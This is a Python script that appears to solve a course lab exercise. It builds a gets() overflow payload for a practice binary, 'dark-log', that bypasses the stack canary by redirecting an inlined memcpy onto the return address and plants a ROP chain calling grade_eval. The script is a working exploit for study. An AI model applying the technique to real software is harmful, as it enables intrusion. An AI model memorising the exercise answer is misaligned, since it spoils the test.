#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log (canary bypass).

dark-log enables the stack protector. The struct in input() fixes the
layout (rbp-relative):

  expression  rbp-0x120 .. rbp-0xA1   (128 bytes, receives gets() input)
  logMsg      rbp-0xA0  .. rbp-0x21   (128 bytes)
  len         rbp-0x20  .. rbp-0x1D   (4 bytes)
  pad         rbp-0x18  .. rbp-0x11   (8 bytes)
  canary      rbp-0x8                 (must not be modified)
  saved rbp   rbp
  ret address rbp+8      (= expression + 0x128 = expression + 296)

The compiler inlined memcpy(logMsg + len, expression, 128) as 16 movq
pairs. The destination is controlled by len. We abuse this copy:

1. gets() writes exactly 260 bytes: 256 bytes of filler, then len = 168
   (0xa8). The NUL terminator lands in pad[0], which is never used.
   The canary is untouched, so the stack protector check passes.
2. With len = 168, the memcpy destination is
   logMsg + 168 = expression + 296 = the return address slot. The copy
   writes expression[0..127] over the return address and the stack
   above it, planting a ROP chain there without ever touching the
   canary or the saved rbp.

ROP chain (written via the memcpy):
  [0 .. 7]   0x4018a3  pop rdi; ret   (inside 41 5f = pop %r15)
  [8 .. 15]  4          argument for grade_eval
  [16 .. 23] 0x4018a4  ret            (printf stack-alignment padding)
  [24 .. 31] 0x401677  grade_eval(4)  -> "Hope A will be your grade!"
  [32 .. 39] 0x401677  grade_eval again (rdi != 4, no output, extra flush)
"""
import struct
import sys

POP_RDI_RET = 0x4018A3
RET = 0x4018A4
GRADE_EVAL = 0x401677
LEN = 168  # dest = logMsg + LEN = expression + 296 = return address

chain = (
    struct.pack("<Q", POP_RDI_RET)
    + struct.pack("<Q", 4)
    + struct.pack("<Q", RET)
    + struct.pack("<Q", GRADE_EVAL)
    + struct.pack("<Q", GRADE_EVAL)
)

payload = (
    chain
    + b"A" * (256 - len(chain))     # filler up to the len field
    + struct.pack("<I", LEN)        # f.len = 168
    + b"\n"
)

sys.stdout.buffer.write(payload)
